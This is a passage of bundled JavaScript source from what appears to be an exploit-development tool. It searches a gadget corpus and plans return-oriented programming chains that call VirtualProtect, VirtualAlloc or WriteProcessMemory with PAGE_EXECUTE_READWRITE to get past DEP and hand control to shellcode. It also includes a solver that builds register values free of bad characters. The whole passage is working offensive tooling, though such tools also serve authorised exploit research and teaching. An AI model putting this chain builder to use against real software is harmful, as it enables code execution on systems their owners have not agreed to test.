      { value: (_b = params.flAllocationType) != null ? _b : 4096, placeholder: "FL_ALLOCATION_TYPE", comment: "flAllocationType = MEM_COMMIT" },
      { value: (_c = params.flProtect) != null ? _c : 64, placeholder: "FL_PROTECT", comment: "flProtect = PAGE_EXECUTE_READWRITE" }
    ], params.badchars);
  }
  function isPushadRet(gadget) {
    if (gadget.instructions.length !== 2) {
      return false;
    }
    const [pushad, ret] = gadget.instructions;
    return pushad.mnemonic === "pushad" && ret.mnemonic === "ret" && ret.operands.length === 0;
  }
  function findPushadRet(index) {
    return index.gadgets.filter((gadget) => isPushadRet(gadget) && firstKnownAddress(gadget) !== void 0).sort((a, b) => gadgetStability(a) - gadgetStability(b) || b.score - a.score)[0];
  }
  function isPlainRet(gadget) {
    return gadget.instructions.length === 1 && gadget.instructions[0].mnemonic === "ret" && gadget.instructions[0].operands.length === 0;
  }
  function findPlainRet(index) {
    return index.gadgets.filter((gadget) => isPlainRet(gadget) && firstKnownAddress(gadget) !== void 0).sort((a, b) => gadgetStability(a) - gadgetStability(b) || b.score - a.score)[0];
  }
  function named(value, placeholder) {
    return value === void 0 ? { placeholder } : { value: value >>> 0 };
  }
  function hasBadchar(value, badchars) {
    const w = value >>> 0;
    for (let i = 0; i < 4; i++) {
      if (badchars.has(w >>> i * 8 & 255)) return true;
    }
    return false;
  }
  function planPushadChain(index, specs, label, mode, constraints = [], badchars = [], setupSolver, preferStable) {
    const steps = [];
    const satisfied = [];
    const unsatisfied = [];
    const placeholders = /* @__PURE__ */ new Set();
    const bc = new Set(badchars.map((b) => b & 255));
    const taintedTargets = {};
    const directSpecs = [];
    for (const spec of specs) {
      if (spec.missingReason) {
        unsatisfied.push({ register: spec.register, reason: spec.missingReason });
      } else if (spec.placeholder === void 0 && spec.value !== void 0 && bc.size > 0 && hasBadchar(spec.value, bc)) {
        taintedTargets[spec.register] = spec.value >>> 0;
      } else {
        directSpecs.push(spec);
      }
    }
    if (Object.keys(taintedTargets).length > 0) {
      if (!setupSolver) {
        for (const [register2, value] of Object.entries(taintedTargets)) {
          unsatisfied.push({ register: register2, reason: `value ${hex32(value)} contains badchars and no value solver is available to construct it` });
        }
      } else {
        const setup = setupSolver(index, taintedTargets, badchars, preferStable);
        steps.push(...setup.steps);
        satisfied.push(...setup.ordered);
        unsatisfied.push(...setup.unresolved);
      }
    }
    for (const spec of directSpecs) {
      const selection = selectPopGadget(index, spec.register);
      if (!selection) {
        const reason = index.loadRegister(spec.register).length > 0 ? "only multi-pop or address-less load gadgets available" : "no pop gadget found for register";
        unsatisfied.push({ register: spec.register, reason });
        continue;
      }
      const retSuffix = selection.retImm > 0 ? ` ${selection.retImm}` : "";
      steps.push({ kind: "gadget", address: firstKnownAddress(selection.gadget), comment: `pop ${spec.register} ; ret${retSuffix}` });
      if (spec.placeholder) {
        placeholders.add(spec.placeholder);
        steps.push({ kind: "value", placeholder: spec.placeholder, comment: `${spec.register} = ${spec.placeholder} (${spec.meaning})` });
      } else {
        steps.push({ kind: "value", value: spec.value >>> 0, comment: `${spec.register} = ${hex32(spec.value)} (${spec.meaning})` });
      }
      steps.push(...retImmPadding(selection.retImm));
      satisfied.push(spec.register);
    }
    const pushad = findPushadRet(index);
    if (pushad) {
      steps.push({ kind: "gadget", address: firstKnownAddress(pushad), comment: `pushad ; ret (builds the ${label} call frame and dispatches)` });
    } else {
      unsatisfied.push({ register: "pushad", reason: "no pushad ; ret gadget in corpus" });
    }
    const finalSteps = fixRetImmPadding(steps);
    return {
      steps: finalSteps,
      satisfied,
      unsatisfied,
      placeholders: [...placeholders],
      constraints,
      hasPushad: pushad !== void 0,
      mode,
      stackBytes: finalSteps.length * 4
    };
  }
  function virtualProtectDirectSpecs(params) {
    var _a;
    const flNewProtect = ((_a = params.flNewProtect) != null ? _a : 64) >>> 0;
    return [
      __spreadProps(__spreadValues({ register: "edi" }, named(params.virtualProtect, "VIRTUALPROTECT")), { meaning: "VirtualProtect (RET dispatches here)" }),
      __spreadProps(__spreadValues({ register: "esi" }, named(params.returnAddress, "RETURN_ADDR")), { meaning: "return address after VirtualProtect (e.g. jmp esp)" }),
      __spreadProps(__spreadValues({ register: "ebp" }, named(params.lpAddress, "LP_ADDRESS")), { meaning: "lpAddress (shellcode start)" }),
      { register: "ebx", value: flNewProtect, meaning: "flNewProtect = PAGE_EXECUTE_READWRITE" },
      __spreadProps(__spreadValues({ register: "edx" }, named(params.writable, "WRITABLE")), { meaning: "lpflOldProtect (writable dummy)" }),
      __spreadProps(__spreadValues({ register: "ecx" }, named(params.writable, "WRITABLE")), { meaning: "unused by VirtualProtect (writable)" }),
      { register: "eax", value: 2425393296, meaning: "unused by VirtualProtect (junk)" }
    ];
  }
  function virtualProtectRetSlideSpecs(params, retGadget) {
    var _a, _b;
    const retAddress = params.retGadget !== void 0 ? params.retGadget >>> 0 : retGadget ? Number(firstKnownAddress(retGadget)) : void 0;
    const dwSize = ((_a = params.dwSize) != null ? _a : 513) >>> 0;
    const flNewProtect = ((_b = params.flNewProtect) != null ? _b : 64) >>> 0;
    return [
      __spreadProps(__spreadValues({
        register: "edi"
      }, retAddress === void 0 ? {} : { value: retAddress }), {
        missingReason: retAddress === void 0 ? "no plain ret gadget in corpus for RET-slide dispatch" : void 0,
        meaning: "RET-slide gadget (first ret pops ESI into EIP)"
      }),
      __spreadProps(__spreadValues({ register: "esi" }, named(params.virtualProtect, "VIRTUALPROTECT")), { meaning: "VirtualProtect (called by RET-slide)" }),
      __spreadProps(__spreadValues({ register: "ebp" }, named(params.returnAddress, "RETURN_ADDR")), { meaning: "return address after VirtualProtect (e.g. jmp esp)" }),
      { register: "ebx", value: dwSize, meaning: "dwSize" },
      { register: "edx", value: flNewProtect, meaning: "flNewProtect = PAGE_EXECUTE_READWRITE" },
      __spreadProps(__spreadValues({ register: "ecx" }, named(params.writable, "WRITABLE")), { meaning: "lpflOldProtect (writable dummy)" }),
      { register: "eax", value: 2425393296, meaning: "unused by VirtualProtect (junk)" }
    ];
  }
  function planVirtualProtect(index, params = {}, setupSolver, preferStable) {
    var _a, _b;
    const mode = (_a = params.mode) != null ? _a : "ret-slide";
    const badchars = (_b = params.badchars) != null ? _b : [];
    const prevHint = getStableAddressHint();
    setStableAddressHint(preferStable != null ? preferStable : prevHint);
    try {
      if (mode === "direct") {
        return planPushadChain(index, virtualProtectDirectSpecs(params), "VirtualProtect", "direct", [
          "direct PUSHAD mode uses saved ESP as dwSize; verify the saved stack pointer is an acceptable size argument before using the chain."
        ], badchars, setupSolver, preferStable);
      }
      return planPushadChain(index, virtualProtectRetSlideSpecs(params, findPlainRet(index)), "VirtualProtect", "ret-slide", [
        "RET-slide PUSHAD mode uses saved ESP as lpAddress; verify ESP points into the shellcode/NOP sled when pushad executes."
      ], badchars, setupSolver, preferStable);
    } finally {
      setStableAddressHint(prevHint);
    }
  }
  function writeProcessMemorySpecs(params) {
    return [
      __spreadProps(__spreadValues({ register: "edi" }, named(params.writeProcessMemory, "WRITEPROCESSMEMORY")), { meaning: "WriteProcessMemory (RET dispatches here)" }),
      __spreadProps(__spreadValues({ register: "esi" }, named(params.returnAddress, "RETURN_ADDR")), { meaning: "return address after WPM (e.g. shellcode or jmp esp)" }),
      { register: "ebp", value: 4294967295, meaning: "hProcess = GetCurrentProcess() pseudo-handle" },
      __spreadProps(__spreadValues({ register: "ebx" }, named(params.lpBuffer, "LP_BUFFER")), { meaning: "lpBuffer (source \u2014 shellcode on stack)" }),
      __spreadProps(__spreadValues({ register: "edx" }, named(params.nSize, "NSIZE")), { meaning: "nSize (shellcode byte count)" }),
      __spreadProps(__spreadValues({ register: "ecx" }, named(params.writable, "WRITABLE")), { meaning: "lpNumberOfBytesWritten (writable dummy)" }),
      { register: "eax", value: 2425393296, meaning: "unused by WPM (nop sled)" }
    ];
  }
  function planWriteProcessMemory(index, params = {}, setupSolver, preferStable) {
    var _a;
    const prevHint = getStableAddressHint();
    setStableAddressHint(preferStable != null ? preferStable : prevHint);
    try {
      return planPushadChain(index, writeProcessMemorySpecs(params), "WriteProcessMemory", "direct", [
        "direct PUSHAD WriteProcessMemory uses saved ESP as lpBaseAddress; this is only a DEP bypass if that saved ESP is already an executable destination."
      ], (_a = params.badchars) != null ? _a : [], setupSolver, preferStable);
    } finally {
      setStableAddressHint(prevHint);
    }
  }
  function virtualAllocSpecs(params) {
    var _a, _b;
    const flAllocationType = ((_a = params.flAllocationType) != null ? _a : 4096) >>> 0;
    const flProtect = ((_b = params.flProtect) != null ? _b : 64) >>> 0;
    return [
      __spreadProps(__spreadValues({ register: "edi" }, named(params.virtualAlloc, "VIRTUALALLOC")), { meaning: "VirtualAlloc (RET dispatches here)" }),
      __spreadProps(__spreadValues({ register: "esi" }, named(params.returnAddress, "RETURN_ADDR")), { meaning: "return address after VirtualAlloc (e.g. push eax ; ret)" }),
      __spreadProps(__spreadValues({ register: "ebp" }, named(params.lpAddress, "LP_ADDRESS")), { meaning: "lpAddress (NULL = OS chooses, or specific address)" }),
      { register: "ebx", value: flAllocationType, meaning: `flAllocationType = ${hex32(flAllocationType)} (MEM_COMMIT)` },
      { register: "edx", value: flProtect, meaning: `flProtect = ${hex32(flProtect)} (PAGE_EXECUTE_READWRITE)` },
      { register: "ecx", value: 2425393296, meaning: "unused by VirtualAlloc (junk)" },
      { register: "eax", value: 2425393296, meaning: "unused by VirtualAlloc (junk)" }
    ];
  }
  function planVirtualAlloc(index, params = {}, setupSolver, preferStable) {
    var _a;
    const prevHint = getStableAddressHint();
    setStableAddressHint(preferStable != null ? preferStable : prevHint);
    try {
      return planPushadChain(index, virtualAllocSpecs(params), "VirtualAlloc", "direct", [
        "direct PUSHAD VirtualAlloc uses saved ESP as dwSize; verify this size is acceptable or use a different chain shape."
      ], (_a = params.badchars) != null ? _a : [], setupSolver, preferStable);
    } finally {
      setStableAddressHint(prevHint);
    }
  }

  // src/rop/value_solver.ts
  var MASK32 = BigInt(4294967295);
  function widthMask(width) {
    return width === 8 ? (BigInt(1) << BigInt(64)) - BigInt(1) : MASK32;
  }
  function toWidth(value, width) {
    return value & widthMask(width);
  }
  function toBig(value) {
    return typeof value === "bigint" ? value : BigInt(Math.trunc(value));
  }
  var SCRATCH_CANDIDATES = ["eax", "ecx", "edx", "ebx", "esi", "edi"];
  var SCRATCH_CANDIDATES_X64 = ["rax", "rcx", "rdx", "rbx", "rsi", "rdi", "r8", "r9", "r10", "r11", "r12", "r13", "r14", "r15"];
  function scratchCandidates(width) {
    return width === 8 ? SCRATCH_CANDIDATES_X64 : SCRATCH_CANDIDATES;
  }
  var SUBREGISTER_PARENT = {
    ax: "eax",
    al: "eax",
    ah: "eax",
    bx: "ebx",
    bl: "ebx",
    bh: "ebx",
    cx: "ecx",
    cl: "ecx",
    ch: "ecx",
    dx: "edx",
    dl: "edx",
    dh: "edx",
    si: "esi",
    di: "edi",
    bp: "ebp",
    sp: "esp"
  };
  var X86_REGISTERS2 = /* @__PURE__ */ new Set([
    "eax",
    "ebx",
    "ecx",
    "edx",
    "esi",
    "edi",
    "ebp",
    "esp",
    // x64 full registers are valid identities too (their 32/16/8-bit sub-register
    // forms are not mapped here because the recipes operate on full registers).
    "rax",
    "rbx",
    "rcx",
    "rdx",
    "rsi",
    "rdi",
    "rbp",
    "rsp",
    "r8",
    "r9",
    "r10",
    "r11",
    "r12",
    "r13",
    "r14",
    "r15",
    ...Object.keys(SUBREGISTER_PARENT)
  ]);
  var WRITE_DEST_MNEMONICS = /* @__PURE__ */ new Set([
    "mov",
    "movzx",
    "movsx",
    "lea",
    "xor",
    "or",
    "and",
    "add",
    "sub",
    "adc",
    "sbb",
    "inc",
    "dec",
    "neg",
    "not",
    "imul",
    "shl",
    "shr",
    "sar",
    "sal",
    "rol",
    "ror",
    "bswap",
    "xadd",
    "cmovz",
    "cmovnz",
    "cmove",
    "cmovne"
  ]);
  var STACK_UNSAFE_MNEMONICS = /* @__PURE__ */ new Set(["push", "pusha", "pushad", "leave", "enter", "call", "jmp", "int", "iret"]);
  function normalizeRegister(operand) {
    var _a;
    const reg = operand == null ? void 0 : operand.trim().toLowerCase();
    if (!reg || !X86_REGISTERS2.has(reg)) return void 0;
    return (_a = SUBREGISTER_PARENT[reg]) != null ? _a : reg;
  }
  function parseImmediate(operand) {
    if (operand === void 0) return void 0;
    const t = operand.trim().toLowerCase();
    if (/^0x[0-9a-f]+$/.test(t)) return parseInt(t, 16);
    if (/^[0-9]+$/.test(t)) return parseInt(t, 10);
    if (/^[0-9a-f]+h$/.test(t)) return parseInt(t.slice(0, -1), 16);
    return void 0;
  }
  function gadgetEffects(gadget) {
    var _a, _b, _c;
    const insns = gadget.instructions;
    const clobbers = /* @__PURE__ */ new Set();
    const fillers = [];
    let safe = true;
    let reason;
    const markUnsafe = (why) => {
      if (safe) {
        safe = false;
        reason = why;
      }
    };
    for (let i = 1; i < insns.length; i++) {
      const insn = insns[i];
      const mnemonic = insn.mnemonic.trim().toLowerCase();
      if (mnemonic === "ret" || mnemonic === "retn") break;
      const rawDst = (_a = insn.operands[0]) == null ? void 0 : _a.trim().toLowerCase();
      const dst = normalizeRegister(insn.operands[0]);
      if (mnemonic === "pop") {
        clobbers.add((_b = dst != null ? dst : rawDst) != null ? _b : "?");
        fillers.push({ kind: "value", value: 1094795585, comment: `junk (${rawDst != null ? rawDst : "?"} side effect)` });
        continue;
      }
      if ((mnemonic === "add" || mnemonic === "sub") && rawDst === "esp") {
        const imm = parseImmediate(insn.operands[1]);
        if (imm === void 0 || imm % 4 !== 0) {
          markUnsafe(`${mnemonic} esp, ${(_c = insn.operands[1]) != null ? _c : "?"} is not a paddable 4-byte multiple`);
          continue;
        }
        if (mnemonic === "sub") {
          markUnsafe(`sub esp, 0x${imm.toString(16)} shifts ESP back into consumed stack`);
          continue;
        }
        for (let k = 0; k < imm / 4; k++) {
          fillers.push({ kind: "value", value: 1094795585, comment: `junk (add esp, 0x${imm.toString(16)})` });
        }
        continue;
      }
      if (STACK_UNSAFE_MNEMONICS.has(mnemonic)) {
        markUnsafe(`${mnemonic} alters ESP/control unpredictably`);
        continue;
      }
      if (dst === "esp") {
        markUnsafe(`${mnemonic} writes ESP directly`);
        continue;
      }
      if (mnemonic === "xchg") {
        const a = normalizeRegister(insn.operands[0]);
        const b = normalizeRegister(insn.operands[1]);
        if (a === "esp" || b === "esp") {
          markUnsafe("xchg with ESP");
          continue;
        }
        if (a) clobbers.add(a);
        if (b) clobbers.add(b);
        continue;
      }
      if (mnemonic === "cmp" || mnemonic === "test" || mnemonic === "nop") continue;
      if (dst) {
        clobbers.add(dst);
      }
    }
    return { clobbers: [...clobbers], fillers, safe, reason };
  }
  function poppedRegisterSurvives(gadget, reg) {
    var _a;
    const insns = gadget.instructions;
    const target = (_a = SUBREGISTER_PARENT[reg]) != null ? _a : reg;
    for (let i = 1; i < insns.length; i++) {
      const insn = insns[i];
      const mnemonic = insn.mnemonic.trim().toLowerCase();
      if (mnemonic === "ret" || mnemonic === "retn") break;
      const dst = normalizeRegister(insn.operands[0]);
      if (mnemonic === "pop" && dst === target) return false;
      if (mnemonic === "xchg") {
        const a = normalizeRegister(insn.operands[0]);
        const b = normalizeRegister(insn.operands[1]);
        if (a === target || b === target) return false;
        continue;
      }
      if (WRITE_DEST_MNEMONICS.has(mnemonic) && dst === target) return false;
    }
    return true;
  }
  function registerFinalWriteMnemonic(gadget, reg) {
    var _a;
    const target = (_a = SUBREGISTER_PARENT[reg]) != null ? _a : reg;
    let last;
    const insns = gadget.instructions;
    for (let i = 0; i < insns.length; i++) {
      const insn = insns[i];
      const mnemonic = insn.mnemonic.trim().toLowerCase();
      if (mnemonic === "ret" || mnemonic === "retn") break;
      const dst = normalizeRegister(insn.operands[0]);
      if (mnemonic === "pop" && dst === target) {
        last = "pop";
        continue;
      }
      if (mnemonic === "xchg") {
        const a = normalizeRegister(insn.operands[0]);
        const b = normalizeRegister(insn.operands[1]);
        if (a === target || b === target) last = "xchg";
        continue;
      }
      if (WRITE_DEST_MNEMONICS.has(mnemonic) && dst === target) last = mnemonic;
    }
    return last;
  }
  var OPERATION_MNEMONIC = {
    REGISTER_NEGATE: "neg",
    REGISTER_NOT: "not",
    REGISTER_ADD: "add",
    REGISTER_SUB: "sub"
  };
  function collectClobbers(primaryReg, gadgets, scratch) {
    const set = /* @__PURE__ */ new Set([primaryReg]);
    if (scratch) set.add(scratch);
    for (const gadget of gadgets) {
      for (const reg of gadgetEffects(gadget).clobbers) set.add(reg);
    }
    return [...set];
  }
  function isBadcharFree(value, badchars, width) {
    if (badchars.size === 0) return true;
    const v = toWidth(value, width);
    const byteMask = BigInt(255);
    for (let i = 0; i < width; i++) {
      if (badchars.has(Number(v >> BigInt(i * 8) & byteMask))) return false;
    }
    return true;
  }
  var MAX_RET_IMM = 64;
  function gadgetIsStable(gadget) {
    const addr = firstKnownAddress(gadget);
    return addr === void 0 ? true : isAddressStable(addr);
  }
  function selectBest(candidates2, preserve) {
    const withAddr = candidates2.map((g) => ({ gadget: g, retImm: retImmBytes(g), effects: gadgetEffects(g) })).filter((s) => s.retImm >= 0 && s.retImm <= MAX_RET_IMM && firstKnownAddress(s.gadget) !== void 0).filter((s) => s.effects.safe).filter((s) => !preserve || !s.effects.clobbers.some((r) => preserve.has(r)));
    if (withAddr.length === 0) return void 0;
    withAddr.sort((a, b) => {
      const aStable = gadgetIsStable(a.gadget) ? 0 : 1;
      const bStable = gadgetIsStable(b.gadget) ? 0 : 1;
      if (aStable !== bStable) return aStable - bStable;
      if (a.retImm !== b.retImm) return a.retImm - b.retImm;
      const aCost = a.effects.clobbers.length + a.effects.fillers.length;
      const bCost = b.effects.clobbers.length + b.effects.fillers.length;
      if (aCost !== bCost) return aCost - bCost;
      return b.gadget.score - a.gadget.score;
    });
    return { gadget: withAddr[0].gadget, retImm: withAddr[0].retImm };
  }
  function gadgetStep(sel, comment) {
    return { kind: "gadget", address: firstKnownAddress(sel.gadget), comment };
  }
  function valueStep(value, comment, width) {
    const v = toWidth(value, width);
    const low = Number(v & MASK32);
    return width === 8 ? { kind: "value", value: low, valueBig: v, comment } : { kind: "value", value: low, comment };
  }
  function extraPopSteps(gadget) {
    return gadgetEffects(gadget).fillers;
  }
  function capKey(kind, register2, targetRegister) {
    return [kind, register2 != null ? register2 : "", targetRegister != null ? targetRegister : ""].join(":");
  }
  function findPopGadget(index, reg, preserve) {
    var _a;
    const candidates2 = (_a = index.capabilityMap.get(capKey("LOAD_REGISTER", reg))) != null ? _a : [];
    const purePopRet = candidates2.filter((g) => {
      var _a2;
      if (g.instructions.length < 2) return false;
      const last = g.instructions[g.instructions.length - 1];
      if (last.mnemonic !== "ret") return false;
      return g.instructions[0].mnemonic === "pop" && ((_a2 = g.instructions[0].operands[0]) == null ? void 0 : _a2.trim().toLowerCase()) === reg && poppedRegisterSurvives(g, reg);
    });
    return selectBest(purePopRet, preserve);
  }
  function findZeroGadget(index, reg, preserve) {
    var _a;
    const candidates2 = (_a = index.capabilityMap.get(capKey("ZERO_REGISTER", reg))) != null ? _a : [];
    const pureXorRet = candidates2.filter((g) => {
      var _a2, _b;
      if (g.instructions.length !== 2) return false;
      const [xor, ret] = g.instructions;
      return xor.mnemonic === "xor" && ((_a2 = xor.operands[0]) == null ? void 0 : _a2.trim().toLowerCase()) === reg && ((_b = xor.operands[1]) == null ? void 0 : _b.trim().toLowerCase()) === reg && ret.mnemonic === "ret";
    });
    return selectBest(pureXorRet, preserve);
  }
  function findUnaryGadget(index, kind, reg, preserve) {
    var _a;
    const candidates2 = (_a = index.capabilityMap.get(capKey(kind, reg))) != null ? _a : [];
    const expected = OPERATION_MNEMONIC[kind];
    const valid = candidates2.filter((g) => {
      const last = g.instructions[g.instructions.length - 1];
      if ((last == null ? void 0 : last.mnemonic) !== "ret") return false;
      return expected === void 0 || registerFinalWriteMnemonic(g, reg) === expected;
    });
    return selectBest(valid, preserve);
  }
  function findBinaryGadget(index, kind, dst, src, preserve) {
    var _a;
    const candidates2 = (_a = index.capabilityMap.get(capKey(kind, dst, src))) != null ? _a : [];
    const expected = OPERATION_MNEMONIC[kind];
    const valid = candidates2.filter((g) => {
      const last = g.instructions[g.instructions.length - 1];
      if ((last == null ? void 0 : last.mnemonic) !== "ret") return false;
      return expected === void 0 || registerFinalWriteMnemonic(g, dst) === expected;
    });
    return selectBest(valid, preserve);
  }
  function emitGadgetWithSideEffects(sel, comment) {
    const steps = [gadgetStep(sel, comment)];
    steps.push(...extraPopSteps(sel.gadget));
    steps.push(...retImmPadding(sel.retImm));
    return steps;
  }
  function repeatByte(byte, width) {
    let v = BigInt(0);
    for (let i = 0; i < width; i++) v |= BigInt(byte) << BigInt(i * 8);
    return v;
  }
  function findTwoValueDecomposition(target, badchars, mode, width) {
    const mask = widthMask(width);
    const t = target & mask;
    const headBytes = [
      1,
      2,
      3,
      4,
      5,
      6,
      7,
      8,
      9,
      11,
      12,
      14,
      15,
      16,
      17,
      32,
      48,
      64,
      80,
      127,
      128,
      254
    ];
    const probes = headBytes.map((byte) => repeatByte(byte, width));
    if (width === 4) probes.push(BigInt(305419896));
    probes.push(repeatByte(85, width), repeatByte(170, width));
    for (const a of probes) {
      if (!isBadcharFree(a, badchars, width)) continue;
      const b = (mode === "add" ? t - a : a - t) & mask;
      if (isBadcharFree(b, badchars, width)) return { a, b };
    }
    for (let ab0 = 1; ab0 < 256; ab0++) {
      if (badchars.has(ab0)) continue;
      const a = repeatByte(ab0, width);
      const b = (mode === "add" ? t - a : a - t) & mask;
      if (isBadcharFree(b, badchars, width)) return { a, b };
    }
    return void 0;
  }
  function valueComment2(reg, value, width) {
    return `${reg} = ${hexWord(value, width)}`;
  }
  function tryDirect(index, reg, value, badchars, preserve, width) {
    if (!isBadcharFree(value, badchars, width)) return void 0;
    const pop = findPopGadget(index, reg, preserve);
    if (!pop) return void 0;
    const steps = [
      ...emitGadgetWithSideEffects(pop, `pop ${reg}`)
    ];
    steps.splice(1, 0, valueStep(value, valueComment2(reg, value, width), width));
    return { steps, recipe: "direct", stackBytes: steps.length * width, clobbers: collectClobbers(reg, [pop.gadget]) };
  }
  function tryNegate(index, reg, value, badchars, preserve, width) {
    const negValue = toWidth(-value, width);
    if (!isBadcharFree(negValue, badchars, width)) return void 0;
    const pop = findPopGadget(index, reg, preserve);
    const neg = findUnaryGadget(index, "REGISTER_NEGATE", reg, preserve);
    if (!pop || !neg) return void 0;
    const steps = [
      ...emitGadgetWithSideEffects(pop, `pop ${reg}`)
    ];
    steps.splice(1, 0, valueStep(negValue, `${reg} = neg(${hexWord(value, width)}) = ${hexWord(negValue, width)}`, width));
    steps.push(...emitGadgetWithSideEffects(neg, `neg ${reg} -> ${hexWord(value, width)}`));
    return { steps, recipe: "negate", stackBytes: steps.length * width, clobbers: collectClobbers(reg, [pop.gadget, neg.gadget]) };
  }
  function tryComplement(index, reg, value, badchars, preserve, width) {
    const notValue = toWidth(value, width) ^ widthMask(width);
    if (!isBadcharFree(notValue, badchars, width)) return void 0;
    const pop = findPopGadget(index, reg, preserve);
    const not = findUnaryGadget(index, "REGISTER_NOT", reg, preserve);
    if (!pop || !not) return void 0;
    const steps = [
      ...emitGadgetWithSideEffects(pop, `pop ${reg}`)
    ];
    steps.splice(1, 0, valueStep(notValue, `${reg} = not(${hexWord(value, width)}) = ${hexWord(notValue, width)}`, width));
    steps.push(...emitGadgetWithSideEffects(not, `not ${reg} -> ${hexWord(value, width)}`));
    return { steps, recipe: "complement", stackBytes: steps.length * width, clobbers: collectClobbers(reg, [pop.gadget, not.gadget]) };
  }
  function tryTwoOp(index, reg, value, badchars, preserve, mode, width) {
    const decomp = findTwoValueDecomposition(value, badchars, mode, width);
    if (!decomp) return void 0;
    const capKind = mode === "add" ? "REGISTER_ADD" : "REGISTER_SUB";
    const pop = findPopGadget(index, reg, preserve);
    if (!pop) return void 0;
    let best;
    for (const scratch of scratchCandidates(width)) {
      if (scratch === reg || preserve.has(scratch)) continue;
      const binGadget = findBinaryGadget(index, capKind, reg, scratch, preserve);
      if (!binGadget) continue;
      const scratchPop = findPopGadget(index, scratch, preserve);
      if (!scratchPop) continue;
      const steps = [];
      const popSteps = emitGadgetWithSideEffects(pop, `pop ${reg}`);
      popSteps.splice(1, 0, valueStep(decomp.a, `${reg} = ${hexWord(decomp.a, width)}`, width));
      steps.push(...popSteps);
      const scratchSteps = emitGadgetWithSideEffects(scratchPop, `pop ${scratch}`);
      scratchSteps.splice(1, 0, valueStep(decomp.b, `${scratch} = ${hexWord(decomp.b, width)}`, width));
      steps.push(...scratchSteps);
      const op4 = mode === "add" ? "add" : "sub";
      steps.push(...emitGadgetWithSideEffects(binGadget, `${op4} ${reg}, ${scratch} -> ${hexWord(value, width)}`));
      const recipe = {
        steps,
        recipe: mode === "add" ? "two-add" : "two-sub",
        scratchRegister: scratch,
        stackBytes: steps.length * width,
        clobbers: collectClobbers(reg, [pop.gadget, scratchPop.gadget, binGadget.gadget], scratch)
      };
      if (!best || recipe.stackBytes < best.stackBytes) best = recipe;
    }
    return best;
  }
  function tryZeroAdd(index, reg, value, badchars, preserve, width) {
    if (!isBadcharFree(value, badchars, width)) return void 0;
    const zero = findZeroGadget(index, reg, preserve);
    if (!zero) return void 0;
    for (const scratch of scratchCandidates(width)) {
      if (scratch === reg || preserve.has(scratch)) continue;
      const addGadget = findBinaryGadget(index, "REGISTER_ADD", reg, scratch, preserve);
      if (!addGadget) continue;
      const scratchPop = findPopGadget(index, scratch, preserve);
      if (!scratchPop) continue;
      const steps = [];
      steps.push(...emitGadgetWithSideEffects(zero, `xor ${reg}, ${reg}`));
      const scratchSteps = emitGadgetWithSideEffects(scratchPop, `pop ${scratch}`);
      scratchSteps.splice(1, 0, valueStep(value, `${scratch} = ${hexWord(value, width)}`, width));
      steps.push(...scratchSteps);
      steps.push(...emitGadgetWithSideEffects(addGadget, `add ${reg}, ${scratch} -> ${hexWord(value, width)}`));
      return {
        steps,
        recipe: "zero-add",
        scratchRegister: scratch,
        stackBytes: steps.length * width,
        clobbers: collectClobbers(reg, [zero.gadget, scratchPop.gadget, addGadget.gadget], scratch)
      };
    }
    return void 0;
  }
  function tryZeroSubNeg(index, reg, value, badchars, preserve, width) {
    if (!isBadcharFree(value, badchars, width)) return void 0;
    const zero = findZeroGadget(index, reg, preserve);
    const neg = findUnaryGadget(index, "REGISTER_NEGATE", reg, preserve);
    if (!zero || !neg) return void 0;
    for (const scratch of scratchCandidates(width)) {
      if (scratch === reg || preserve.has(scratch)) continue;
      const subGadget = findBinaryGadget(index, "REGISTER_SUB", reg, scratch, preserve);
      if (!subGadget) continue;
      const scratchPop = findPopGadget(index, scratch, preserve);
      if (!scratchPop) continue;
      const steps = [];
      steps.push(...emitGadgetWithSideEffects(zero, `xor ${reg}, ${reg}`));
      const scratchSteps = emitGadgetWithSideEffects(scratchPop, `pop ${scratch}`);
      scratchSteps.splice(1, 0, valueStep(value, `${scratch} = ${hexWord(value, width)}`, width));
      steps.push(...scratchSteps);
      steps.push(...emitGadgetWithSideEffects(subGadget, `sub ${reg}, ${scratch} -> neg(${hexWord(value, width)})`));
      steps.push(...emitGadgetWithSideEffects(neg, `neg ${reg} -> ${hexWord(value, width)}`));
      return {
        steps,
        recipe: "zero-sub-neg",
        scratchRegister: scratch,
        stackBytes: steps.length * width,
        clobbers: collectClobbers(reg, [zero.gadget, scratchPop.gadget, subGadget.gadget, neg.gadget], scratch)
      };
    }
    return void 0;
  }
  function solveValue(index, register2, value, badchars, preserveRegisters = [], preferStable, pointerSize = 4) {
    var _a, _b, _c, _d, _e, _f;
    const reg = register2.trim().toLowerCase();
    const v = toWidth(toBig(value), pointerSize);
    const bc = new Set(badchars.map((b) => b & 255));
    const preserve = new Set(preserveRegisters.map((r) => r.trim().toLowerCase()));
    preserve.delete(reg);
    const prevHint = getStableAddressHint();
    setStableAddressHint(preferStable != null ? preferStable : prevHint);
    try {
      return (_f = (_e = (_d = (_c = (_b = (_a = tryDirect(index, reg, v, bc, preserve, pointerSize)) != null ? _a : tryNegate(index, reg, v, bc, preserve, pointerSize)) != null ? _b : tryComplement(index, reg, v, bc, preserve, pointerSize)) != null ? _c : tryTwoOp(index, reg, v, bc, preserve, "add", pointerSize)) != null ? _d : tryTwoOp(index, reg, v, bc, preserve, "sub", pointerSize)) != null ? _e : tryZeroAdd(index, reg, v, bc, preserve, pointerSize)) != null ? _f : tryZeroSubNeg(index, reg, v, bc, preserve, pointerSize);
    } finally {
      setStableAddressHint(prevHint);
    }
  }
  function solveAllRecipes(index, register2, value, badchars, preserveRegisters = [], preferStable, pointerSize = 4) {
    const reg = register2.trim().toLowerCase();
    const v = toWidth(toBig(value), pointerSize);
    const bc = new Set(badchars.map((b) => b & 255));
    const preserve = new Set(preserveRegisters.map((r) => r.trim().toLowerCase()));
    preserve.delete(reg);
    const prevHint = getStableAddressHint();
    setStableAddressHint(preferStable != null ? preferStable : prevHint);
    try {
      const recipes = [];
      const tryPush = (r) => {
        if (r) recipes.push(r);
      };
      tryPush(tryDirect(index, reg, v, bc, preserve, pointerSize));
      tryPush(tryNegate(index, reg, v, bc, preserve, pointerSize));
      tryPush(tryComplement(index, reg, v, bc, preserve, pointerSize));
      tryPush(tryTwoOp(index, reg, v, bc, preserve, "add", pointerSize));
      tryPush(tryTwoOp(index, reg, v, bc, preserve, "sub", pointerSize));
      tryPush(tryZeroAdd(index, reg, v, bc, preserve, pointerSize));
      tryPush(tryZeroSubNeg(index, reg, v, bc, preserve, pointerSize));
      recipes.sort((a, b) => a.stackBytes - b.stackBytes);
      return recipes;
    } finally {
      setStableAddressHint(prevHint);
    }
  }

  // src/rop/register_setup.ts
